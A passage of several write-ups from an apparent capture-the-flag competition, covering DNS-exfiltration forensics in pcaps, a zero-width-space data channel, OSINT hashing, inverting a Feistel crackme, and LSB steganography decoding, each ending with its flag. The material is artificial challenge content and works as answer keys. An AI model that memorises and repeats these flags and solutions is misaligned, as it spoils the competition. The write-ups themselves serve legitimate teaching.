We check the contents of `incident.txt` and `dhcp-leases.csv`:

```bash
$ cat incident.txt
Incident window: 2026-10-11T17:00:00Z through 2026-10-11T17:10:00Z.
Resolver: 10.26.0.53/UDP 53.
The relevant export was initiated by terminal-TW-204.
DNS TXT labels use pNN.run-ID.archive.lab. TXT data is INDEX/TOTAL:BASE64.
Reassemble by run-ID and index; accept only a complete sequence from the
leased terminal during the incident window. Decode the concatenated Base64.
The answer is the decoded ASCII text; hash it without a newline.

$ cat dhcp-leases.csv
client_id,ipv4,valid_from_utc,valid_until_utc
terminal-TW-204,10.26.5.17,2026-10-11T16:00:00Z,2026-10-11T18:00:00Z
test-laptop,10.26.5.99,2026-10-11T16:00:00Z,2026-10-11T18:00:00Z
```

From this, we know:
- The target host is **`terminal-TW-204`** with IP **`10.26.5.17`** (whereas `10.26.5.99` belongs to `test-laptop`, a decoy).
- We only accept a `run-ID` sequence whose parts are complete (`1/TOTAL` through `TOTAL/TOTAL`).

### Step 2: Inspect DNS TXT Packets with `tshark`

Because `simpang-lima.pcap` is very small (only 16 packets), we can display all DNS response packets (`dns.txt`) directly using `tshark`:

```bash
$ tshark -r simpang-lima.pcap -Y "dns.txt" -T fields -e frame.time_utc -e ip.dst -e dns.qry.name -e dns.txt
2026-10-11T17:03:01.049999000Z	10.26.5.17	p01.run-7.archive.lab	1/5:U0wtMjA0fEFS
2026-10-11T17:03:02.049999000Z	10.26.5.17	p02.run-7.archive.lab	2/5:Q0hJVkUtMTd8
2026-10-11T17:03:03.049999000Z	10.26.5.17	p03.run-7.archive.lab	3/5:MjAyNi0xMC0x
2026-10-11T17:03:04.049999000Z	10.26.5.17	p04.run-7.archive.lab	4/5:MVQxNzowMzox
2026-10-11T17:03:05.049999000Z	10.26.5.17	p05.run-7.archive.lab	5/5:Mlo=
2026-10-11T17:03:16.049999000Z	10.26.5.17	p01.run-8.archive.lab	1/5:U0wtMjA0fEFS
2026-10-11T17:03:17.049999000Z	10.26.5.17	p02.run-8.archive.lab	2/5:Q0hJVkUtMTd8
2026-10-11T17:03:30.049999000Z	10.26.5.99	p01.run-9.archive.lab	1/1:QVVESVQtUEFSVA==
```

From the 8 DNS TXT responses above, it is immediately clear:
1. **`run-9`** was sent to `10.26.5.99` (`test-laptop`), so it does not belong to `terminal-TW-204`.
2. **`run-8`** only contains parts `1/5` and `2/5` (incomplete).
3. **`run-7`** was sent to `10.26.5.17` (`terminal-TW-204`) at `17:03 UTC` and is complete from **`1/5` through `5/5`**.

### Step 3: Concatenate Base64 & Compute SHA-256 Hash

We extract the Base64 chunks from `run-7`, concatenate them, decode to ASCII text, and compute its SHA-256 digest directly in the terminal:

```bash
$ tshark -r simpang-lima.pcap -Y 'ip.dst == 10.26.5.17 && dns.qry.name contains "run-7" && dns.txt' -T fields -e dns.txt | cut -d: -f2 | tr -d '\n' | base64 -d
SL-204|ARCHIVE-17|2026-10-11T17:03:12Z

$ printf "SL-204|ARCHIVE-17|2026-10-11T17:03:12Z" | sha256sum | cut -c1-24
b5531cbc45bfe17eb13942cb
```

## Flag

```text
CF2{simpang_lima_b5531cbc45bfe17eb13942cb}
```

---

---
title: "Soto Semarang"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: misc
difficulty: medium
points: 125
flag_format: "CF2{misc_soto_semarang_...}"
author: "Team CF26-FDD02A8E7756"
---

# Soto Semarang

## Summary

Raw byte inspection (`xxd`) of `receipts.csv` reveals two labels that appear identical on screen: `kuah hangat` (with a standard ASCII space `0x20`) and `kuah​hangat` containing an embedded Unicode *Zero-Width Space* **`U+200B`** (`e2 80 8b`). Filtering for receipts with status **`approved`** and label `kuah\xe2\x80\x8bhangat`, then sorting by `position`, yields exactly **65 consecutive bytes** (`position = 1..65`). Unmasking the linear XOR mask $(13i + 7) \bmod 256$ produces a Base85 string that, once decoded and decompressed (`zlib`), reveals the flag.

## Solution

### Step 1: Read `migration.txt` & Inspect Label Byte Differences in `receipts.csv`

We read `migration.txt` and then inspect the first few lines of `receipts.csv` with `xxd` to spot the character difference in the `label` column:

```bash
$ cat migration.txt
Catatan migrasi data struk.
File receipts.csv berisi struk hasil migrasi dari kasir lama.
Kolom: receipt (ID struk), position (urutan), label (nama item), value (nilai), state (approved = struk sah, void = struk batal).
Struk void tidak diekspor ke pembukuan. Posisi 1-based.

$ head -n 4 receipts.csv | xxd
00000000: 7265 6365 6970 742c 706f 7369 7469 6f6e  receipt,position
00000010: 2c6c 6162 656c 2c76 616c 7565 2c73 7461  ,label,value,sta
00000020: 7465 0d0a 4438 3139 2c36 322c 6b75 6168  te..D819,62,kuah
00000030: 2068 616e 6761 742c 3634 2c61 7070 726f   hangat,64,appro
00000040: 7665 640d 0a48 3638 392c 3436 2c6b 7561  ved..H689,46,kua
00000050: 68e2 808b 6861 6e67 6174 2c32 322c 6170  h...hangat,22,ap
00000060: 7072 6f76 6564 0d0a 4538 3431 2c31 342c  proved..E841,14,
00000070: 6b75 6168 e280 8b68 616e 6761 742c 3132  kuah...hangat,12
00000080: 312c 766f 6964 0d0a                      1,void..
```

The difference is unmistakable:
- In receipt `D819`, `kuah` and `hangat` are separated by an ASCII space `0x20`.
- In receipt `H689`, `kuah` and `hangat` are separated by the 3-byte UTF-8 sequence **`e2 80 8b`** (*Zero-Width Space* `U+200B`).

### Step 2: Filter `approved` Receipts on the `U+200B` Channel & Sort by Position

Per `migration.txt`, `void` receipts are not exported. We filter rows matching label `kuah\xe2\x80\x8bhangat` and status `approved`, then sort numerically by the `position` column (column 2):

```bash
$ grep $'kuah\xe2\x80\x8bhangat.*,approved' receipts.csv | sort -t, -k2,2n | head -n 5
Y305,1,kuah​hangat,100,approved
D364,2,kuah​hangat,48,approved
Q860,3,kuah​hangat,90,approved
Y062,4,kuah​hangat,3,approved
W309,5,kuah​hangat,69,approved

$ grep $'kuah\xe2\x80\x8bhangat.*,approved' receipts.csv | wc -l
65
```

There are exactly **65 consecutive rows** for `position = 1` through `65` with the following `value` sequence:
```text
100,48,90,3,69,15,37,4,75,30,204,221,249,249,200,236,154,204,160,204,77,80,125,23,23,9,18,87,49,246,230,168,192,137,152,184,187,209,181,33,64,78,20,23,7,22,59,7,59,196,217,166,205,141,237,130,175,166,158,123,74,78,83,15,35
```

### Step 3: Remove the XOR Mask, Decode Base85, and Decompress `zlib`

A length of 65 bytes ($13 \times 5$ characters) matches standard **Base85** block encoding (52 binary bytes). A `zlib` stream (`0x78 0x9c`) encoded in Base85 always begins with the two characters **`c$`** (`0x63` = 99, `0x24` = 36).
- At index $i = 0$ (`position = 1`, `value = 100`): $100 \oplus 99 = 7$
- At index $i = 1$ (`position = 2`, `value = 48`): $48 \oplus 36 = 20 = 13(1) + 7$

This indicates each byte is XORed with the linear mask $(13i + 7) \bmod 256$. We strip the XOR mask, then decode Base85 and `zlib`:

```bash
$ grep $'kuah\xe2\x80\x8bhangat.*,approved' receipts.csv | sort -t, -k2,2n | cut -d, -f4 | python3 -c "
import sys, base64, zlib
vals = [int(x) for x in sys.stdin]
b85 = bytes(v ^ ((13 * i + 7) & 0xff) for i, v in enumerate(vals))
print('Base85:', b85.decode())
print('Flag:  ', zlib.decompress(base64.b85decode(b85)).decode())
"
Base85: c${-~Gpf$bEKZIu&M(Q2FHX%(EK1Bvk2g=Yv`9@#OR=!DFfmL@H8f5(PpJg}Yn~5d
Flag:   CF2{misc_soto_semarang_7c98ebfd89841be13c7d}
```

## Flag

```text
CF2{misc_soto_semarang_7c98ebfd89841be13c7d}
```

---

---
title: "Stasiun Tawang"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: network
difficulty: medium
points: 300
flag_format: "CF2{net_stasiun_tawang_...}"
author: "Team CF26-FDD02A8E7756"
---

# Stasiun Tawang

## Summary

Terminal **`TW-17`** transmitted a compressed archive via DNS queries formatted as `session.seq.chunk.crc32.sync.archive.invalid` on **12 October 2026 at 09:20 WIB**. Correlating with the DHCP lease table (`dhcp.csv`) shows that on 12 October, `TW-17` held the IP address **`192.0.2.77`**. Extraction with `tshark` reveals that each sequence number (`000`–`004`) contains duplicate retransmissions as well as decoy packets whose `chunk` string was intentionally reversed. By filtering for unique queries and validating the `CRC32` checksum of each ASCII `chunk`, the five legitimate Base32 fragments can be concatenated, Base32-decoded, and decompressed with `zlib` to recover the flag.

## Solution

### Step 1: Identify Terminal `TW-17`'s IP Address at the Time of the Incident

We inspect `incident.txt` and `dhcp.csv`:

```bash
$ cat incident.txt
Insiden 12 Oktober 2026 09.20 WIB. Ring buffer PCAP memakai waktu sintetis, gunakan identitas sumber dari DHCP pada waktu insiden. Capture RAW/IPv4/UDP. Format sinkronisasi: session.seq.chunk.crc32.sync.archive.invalid; CRC32 dihitung pada teks chunk ASCII. Encoding objek mengikuti format arsip zlib standar setelah base32.

$ cat dhcp.csv
asset,ip,start_utc,end_utc
TW-17,192.0.2.61,2026-10-11T00:00Z,2026-10-12T00:00Z
TW-17,192.0.2.77,2026-10-12T00:00Z,2026-10-13T00:00Z
TW-23,192.0.2.88,2026-10-12T00:00Z,2026-10-13T00:00Z
```

The incident timestamp is **12 October 2026 at 09:20 WIB** (`2026-10-12T02:20Z` in UTC):
- On 11 October, `TW-17` used IP `192.0.2.61` (already expired by the time of the incident).
- On **12 October** (`2026-10-12T00:00Z` to `2026-10-13T00:00Z`), **`TW-17`** held IP address **`192.0.2.77`**.
- IP address `192.0.2.88` belongs to another terminal (`TW-23`).

Therefore, we only need to filter DNS traffic originating from `ip.src == 192.0.2.77`.

### Step 2: Extract Unique DNS Queries with `tshark`

We extract the queried domain names (`dns.qry.name`) from DNS query packets (`dns.flags.response == 0`) sent by `192.0.2.77` toward `sync.archive.invalid`, then pipe through `sort -u` to remove duplicate retransmissions:

```bash
$ tshark -r tawang.pcap -Y 'ip.src == 192.0.2.77 && dns.flags.response == 0 && dns.qry.name contains "sync.archive.invalid"' -T fields -e dns.qry.name | sort -u
b7e4.000.4FJMLWEHLVTR5GHOCP.01810e1a.sync.archive.invalid
b7e4.000.PCOHG5RTVLHEWLMJF4.01810e1a.sync.archive.invalid
b7e4.001.4HRFJ2LWYGTFOGLSEX.67deebb8.sync.archive.invalid
b7e4.001.XESLGOFTGYWL2JFRH4.67deebb8.sync.archive.invalid
b7e4.002.NREYOWWRMGDH5GP4SY.67886973.sync.archive.invalid
b7e4.002.YS4PG5HDGMRWWOYERN.67886973.sync.archive.invalid
b7e4.003.KMJW3DAS2NWFEDGMNV.220ecab4.sync.archive.invalid
b7e4.003.VNMGDEFWN2SAD3WJMK.220ecab4.sync.archive.invalid
b7e4.004.QQ4BPF2AQCAV.399b9605.sync.archive.invalid
b7e4.004.VACQA2FPB4QQ.399b9605.sync.archive.invalid
```

A clear pattern emerges: for every sequence number (`000` through `004`), there are 2 query variants sharing the same `crc32` value, where one string is the exact reversal (*reversed string*) of the other (for example, `4FJMLWEHLVTR5GHOCP` is the reverse of `PCOHG5RTVLHEWLMJF4`).

### Step 3: Validate CRC32, Base32-Decode, & Decompress Zlib

We check which candidate in each sequence `000`–`004` has a `crc32` value matching its ASCII `chunk` string using the `crc32` utility in the terminal:

```bash
$ for q in $(tshark -r tawang.pcap -Y 'ip.src == 192.0.2.77 && dns.flags.response == 0 && dns.qry.name contains "sync.archive.invalid"' -T fields -e dns.qry.name | sort -u); do
  seq=$(echo "$q" | cut -d. -f2)
  chunk=$(echo "$q" | cut -d. -f3)
  crc=$(echo "$q" | cut -d. -f4)
  calc=$(crc32 <(printf "%s" "$chunk"))
  [ "$crc" = "$calc" ] && echo "$seq: $chunk (crc32=$calc VALID)"
done
000: PCOHG5RTVLHEWLMJF4 (crc32=01810e1a VALID)
001: XESLGOFTGYWL2JFRH4 (crc32=67deebb8 VALID)
002: YS4PG5HDGMRWWOYERN (crc32=67886973 VALID)
003: KMJW3DAS2NWFEDGMNV (crc32=220ecab4 VALID)
004: VACQA2FPB4QQ (crc32=399b9605 VALID)
```

After concatenating all five valid fragments (`000` through `004`) and appending `====` padding so the Base32 length is a multiple of 8 characters (`84 + 4 = 88`), we decode with `base32 -d` and decompress the `zlib` stream:

```bash
$ printf "PCOHG5RTVLHEWLMJF4XESLGOFTGYWL2JFRH4YS4PG5HDGMRWWOYERNKMJW3DAS2NWFEDGMNVVACQA2FPB4QQ====" | base32 -d | python3 -c "import sys,zlib; print(zlib.decompress(sys.stdin.buffer.read()).decode())"
CF2{net_stasiun_tawang_3f23688e9ec86ed8f458}
```

## Flag

```text
CF2{net_stasiun_tawang_3f23688e9ec86ed8f458}
```

---

---
title: "Tahu Gimbal"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: osint
difficulty: easy
points: 50
flag_format: "CF2{osint_tahu_gimbal_<first 24 characters of SHA256(that text)>}"
author: "Team CF26-FDD02A8E7756"
---

# Tahu Gimbal

## Summary

Based on `ulasan.txt`, the target stall belongs to **Mas Bambang** with a **green cart** (`gerobak hijau`) in the **eastern sector** (`sektor timur`) with status **active** (`aktif`). In `direktori.csv`, the only row matching all of these criteria is **`LP-118`** (`Bambang Tri Laksono,hijau,timur,0427,aktif`) with stall spot number **`0427`**. The string `LP-118|0427` produces the first 24 SHA-256 characters `ae8ce48b3354a033921df804`.

## Solution

### Step 1: Read `ulasan.txt` and Filter `direktori.csv`

We check the contents of `ulasan.txt` and filter `direktori.csv`:

```bash
$ cat ulasan.txt
Ulasan 12 Oktober 2026: Mas Bambang, gerobak hijau, sektor timur. Direktori terlampir berlaku pada tanggal ulasan.

$ grep "Bambang.*hijau,timur,.*,aktif" direktori.csv
LP-118,Bambang Tri Laksono,hijau,timur,0427,aktif
```

From this search result, we obtain:
- `ID_LAPAK`: **`LP-118`**
- `NOMOR_TEMPAT`: **`0427`**

Thus, the canonical answer in `ID_LAPAK|NOMOR_TEMPAT` format is:
```text
LP-118|0427
```

### Step 2: Compute the Flag SHA-256 Hash

We compute the SHA-256 digest of `LP-118|0427` without a trailing newline:

```bash
$ printf "LP-118|0427" | sha256sum
ae8ce48b3354a033921df804a46ddbbbd2e235ab5e553650f03e3823d803fd55  -
```

## Flag

```text
CF2{osint_tahu_gimbal_ae8ce48b3354a033921df804}
```

---

---
title: "Tanjung Mas"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: reverse
difficulty: medium
points: 300
flag_format: "CF2{rev_tanjung_mas_...}"
author: "Team CF26-FDD02A8E7756"
---

# Tanjung Mas

## Summary

The 64-bit ELF binary `manifest` takes an 8-byte `SERIAL8` argument, splits it into two little-endian `uint32` values $(L_0, R_0)$, and encrypts them through a **16-round Feistel network** using 16 round keys stored in `.rodata` (`0x2080`). The final state is compared against $(L_{16}, R_{16}) = (\text{0xbdae4507}, \text{0x781b2a2c})$. By inverting all 16 Feistel rounds in reverse order, we recover the serial **`SKcnbmGE`**, which prints the flag immediately when passed to `./manifest SKcnbmGE`.

## Solution

### Step 1: Read Instructions & Disassemble the `manifest` Binary

We check `README.txt`, then disassemble the `.text` section and inspect the constants in `.rodata` using `objdump`:

```bash
$ cat README.txt
ELF x86-64 Linux, glibc. Jalankan ./manifest SERIAL8. Bila atribut executable hilang saat ekstraksi ZIP, gunakan chmod +x manifest. Analisis statis cukup dan diperbolehkan; tidak memerlukan jaringan atau hak admin.

$ objdump -d -M intel -j .text manifest
...
    11a9: e8 d2 fe ff ff        call   1080 <strlen@plt>
    11ae: 48 83 f8 08           cmp    rax,0x8
    11b2: 74 20                 je     11d4
...
    1205: 48 8d 0d 74 0e 00 00  lea    rcx,[rip+0xe74]        # 0x2080 (16 round keys)
    120c: 4c 8d 41 40           lea    r8,[rcx+0x40]          # 0x20c0 (end of keys)
    1210: 89 d0                 mov    eax,edx                # eax = R
    1212: 33 01                 xor    eax,DWORD PTR [rcx]    # eax = R ^ K[i]
    1214: c1 c0 05              rol    eax,0x5                # eax = ROL32(R ^ K[i], 5)
    1217: 89 d7                 mov    edi,edx                # edi = R
    1219: c1 c7 0d              rol    edi,0xd                # edi = ROL32(R, 13)
    121c: 01 f8                 add    eax,edi                # eax = f(R, K[i])
    121e: 89 d7                 mov    edi,edx                # new_L = R
    1220: 31 f0                 xor    eax,esi                # new_R = L ^ f(R, K[i])
    1222: 89 c2                 mov    edx,eax
    1224: 48 83 c1 04           add    rcx,0x4
    1228: 89 fe                 mov    esi,edi
    122a: 49 39 c8              cmp    r8,rcx
    122d: 75 e1                 jne    1210
    122f: 81 ff 07 45 ae bd     cmp    edi,0xbdae4507         # check L_16 == 0xbdae4507
    1235: 0f 85 c6 00 00 00     jne    1301
    123b: 3d 2c 2a 1b 78        cmp    eax,0x781b2a2c         # check R_16 == 0x781b2a2c
```

We also inspect the contents of `.rodata` at offset `0x2080`:

```bash
$ objdump -s -j .rodata manifest
Contents of section .rodata:
 2000 01000200 75736167 653a206d 616e6966  ....usage: manif
 2010 65737420 53455249 414c3800 73657269  est SERIAL8.seri
 2020 616c2072 656a6563 74656400 00000000  al rejected.....
 2030 00000000 00000000 00000000 00000000  ................
 2040 66b37835 60883a44 980b6022 ea312dbb  f.x5`.:D..`".1-.
 2050 13a07619 b0839328 9a701e15 50b22de4  ..v....(.p..P.-.
 2060 5125d1ef 11b5242a 56000000 00000000  Q%....$*V.......
 2070 00000000 00000000 00000000 00000000  ................
 2080 f78840ba a2dbdfb3 9dd27541 82457716  ..@.......uA.Ew.
 2090 d5c509ea 525b2058 0895b682 5332bf9b  ....R[ X....S2..
 20a0 98f24951 05b6aa0e c43e4383 b828094c  ..IQ.....>C..(.L
 20b0 a4a975b0 ff9bb613 86d6260e 8f3ab8a9  ..u.......&..:..
```

### Step 2: Invert the 16 Feistel Rounds

In each round $i \in \{0, \dots, 15\}$, the Feistel round function executed at addresses `0x1210`–`0x122d` is:
$$f(R, K_i) = \left(\text{ROL}_{32}(R \oplus K_i,\; 5) + \text{ROL}_{32}(R,\; 13)\right) \bmod 2^{32}$$
$$L_{i+1} = R_i, \quad R_{i+1} = L_i \oplus f(R_i, K_i)$$

To invert each round from $(L_{16}, R_{16}) = (\text{0xbdae4507}, \text{0x781b2a2c})$ back to $(L_0, R_0)$, we simply step backward from $K_{15}$ down to $K_0$:
$$R_i = L_{i+1}, \quad L_i = R_{i+1} \oplus f(L_{i+1}, K_i)$$

We run the inverse Feistel calculation in the terminal:

```bash
$ python3 -c "
import struct
rol = lambda v, c: ((v << c) | (v >> (32 - c))) & 0xffffffff
f   = lambda r, k: (rol(r ^ k, 5) + rol(r, 13)) & 0xffffffff
keys = struct.unpack_from('<16I', open('manifest','rb').read(), 0x2080)
L, R = 0xbdae4507, 0x781b2a2c
for k in reversed(keys):
    L, R = R ^ f(L, k), L
print(struct.pack('<II', L, R).decode())
"
SKcnbmGE
```

### Step 3: Run `./manifest` with the Recovered Serial

Having recovered the serial **`SKcnbmGE`**, we execute `./manifest` directly with it as the argument:

```bash
$ ./manifest SKcnbmGE
CF2{rev_tanjung_mas_7d666448bc5641697c86}
```

## Flag

```text
CF2{rev_tanjung_mas_7d666448bc5641697c86}
```

---

---
title: "Tugu Muda"
ctf: "Cyber Frontier 2026 - Online Qualifiers"
date: 2026-10-31
category: forensics
difficulty: hard
points: 500
flag_format: "CF2{for_tugu_muda_...}"
author: "Team CF26-FDD02A8E7756"
---

# Tugu Muda

## Summary

An archive export occurred on **12 October 2026 at 00:04 WIB**. This challenge requires correlating camera event logs (`camera-events.csv` in UTC) with the radio passphrase rotation schedule (`radio-shifts.csv` in WIB/UTC+7) to identify the carrier image, `nonce`, and active `phrase`. Next, the payload is extracted from the Blue (B) channel LSBs at deterministically shuffled pixel coordinates and decrypted according to the `TM3` frame specification in `format-ekspor.txt`.

## Solution

### Step 1: Correlate Incident Timestamps (WIB vs UTC)

The archive export time given in the challenge is **12 October 2026 at 00:04 WIB** (`2026-10-12T00:04:00+07:00`).

1. **Camera Log (`camera-events.csv`):**
   Because the timestamp column in `camera-events.csv` uses UTC (`WIB - 7 hours`), `2026-10-12 00:04:00 WIB` corresponds to **`2026-10-11T17:04:00Z`**. The matching row in `camera-events.csv` is:
   ```text
   export,2026-10-11T17:04:00Z,kamera-42.png,TM-7419
   ```
   This yields the target file **`kamera-42.png`** and the nonce **`TM-7419`**.

2. **Radio Passphrase Schedule (`radio-shifts.csv`):**
   The timestamp `2026-10-12T00:04:00+07:00` falls inside the interval `[2026-10-12T00:00:00+07:00, 2026-10-12T00:15:00+07:00)`. The matching row in `radio-shifts.csv` is:
   ```text
   2026-10-12T00:00:00+07:00,2026-10-12T00:15:00+07:00,lentera-menjaga-arah
   ```
   This gives the active radio passphrase (`phrase`): **`lentera-menjaga-arah`**.

### Step 2: PRNG LSB Extraction & TM3 Frame Decryption

Following the specification in `format-ekspor.txt`:
- Derive the encryption and authentication key: `key = SHA256(UTF8("lentera-menjaga-arah|TM-7419"))`.
- Collect candidate pixel coordinates `(x, y)` in raster order (`y` top-to-bottom, `x` left-to-right) satisfying `(x + 2*y) % 5 == 0`.
- Shuffle the candidate list using `random.Random(int.from_bytes(SHA256(UTF8("TM-7419")).digest(), "big")).shuffle(candidates)`.
- Read the least significant bit (LSB) of the Blue channel (`B & 1`) in the shuffled order, then pack every 8 bits into bytes MSB-first.
- Parse the `TM3` frame structure:
  - 3-byte magic header: `ASCII "TM3"`
  - 2-byte ciphertext length (`uint16 big-endian`)
  - `ciphertext` of that `uint16` length
  - 16-byte authentication tag `HMAC-SHA256(key, ciphertext)[:16]`
- Once the HMAC tag is verified, decrypt `ciphertext` by XORing it against the counter-mode keystream blocks `SHA256(key || counter_uint32_be)` starting at `counter = 0`, then decompress the result with `zlib`.

Run the solver script:

```bash
python3 tugu_muda_analysis/solve.py
```

Full script:

```python
#!/usr/bin/env python3
"""
Tugu Muda - Autonomous Reproducibility Solver Script
Standard DFIR & Cryptographic Extraction
"""

import hashlib
import hmac
import struct
import zlib
import random
from pathlib import Path
from PIL import Image

def solve():
    base_dir = Path(__file__).resolve().parent
    evidence_png = base_dir / "kamera-42.png"
    phrase = "lentera-menjaga-arah"
    nonce = "TM-7419"

    # Step 1: Derive key
    key = hashlib.sha256((phrase + "|" + nonce).encode("utf-8")).digest()

    # Step 2: Open image and extract dimensions
    im = Image.open(evidence_png)
    width, height = im.size
    pixels = im.load()

    # Step 3: Determine candidate pixels in raster order: (x + 2*y) % 5 == 0
    candidates = [
        (x, y)
        for y in range(height)
        for x in range(width)
        if (x + 2 * y) % 5 == 0
    ]

    # Step 4: Deterministic PRNG shuffle using SHA256(UTF8(nonce))
    seed = int.from_bytes(hashlib.sha256(nonce.encode("utf-8")).digest(), "big")
    rng = random.Random(seed)
    rng.shuffle(candidates)

    # Step 5: Read LSB of blue channel (channel B) and assemble bytes (MSB-first)
    bits = [pixels[x, y][2] & 1 for x, y in candidates]
    extracted_bytes = bytes([
        sum((bits[i + b] << (7 - b)) for b in range(8))
        for i in range(0, len(bits) - 7, 8)
    ])

    # Step 6: Parse TM3 Frame
    magic = extracted_bytes[:3]
    assert magic == b"TM3", f"Invalid magic header: {magic}"

    ciphertext_len = struct.unpack(">H", extracted_bytes[3:5])[0]
    ciphertext = extracted_bytes[5:5 + ciphertext_len]
    received_hmac = extracted_bytes[5 + ciphertext_len:5 + ciphertext_len + 16]

    # Step 7: Cryptographic HMAC validation
    computed_hmac = hmac.new(key, ciphertext, hashlib.sha256).digest()[:16]
    assert received_hmac == computed_hmac, "HMAC verification failed!"

    # Step 8: Decrypt ciphertext using SHA256 counter mode keystream
    keystream = bytearray()
    counter = 0
    while len(keystream) < len(ciphertext):
        block = hashlib.sha256(key + struct.pack(">I", counter)).digest()
        keystream.extend(block)
        counter += 1

    keystream = keystream[:len(ciphertext)]
    zlib_payload = bytes(c ^ k for c, k in zip(ciphertext, keystream))

    # Step 9: Zlib decompression
    payload = zlib.decompress(zlib_payload).decode("utf-8")
    print(f"Decryption successful. HMAC Verified: True")
    print(f"Recovered Payload: {payload}")
    return payload

if __name__ == "__main__":
    solve()
```

Output:

```text
Decryption successful. HMAC Verified: True
Recovered Payload: CF2{for_tugu_muda_42751a1dca393b5ac5ce}
```

## Flag

```text
CF2{for_tugu_muda_42751a1dca393b5ac5ce}
```

---
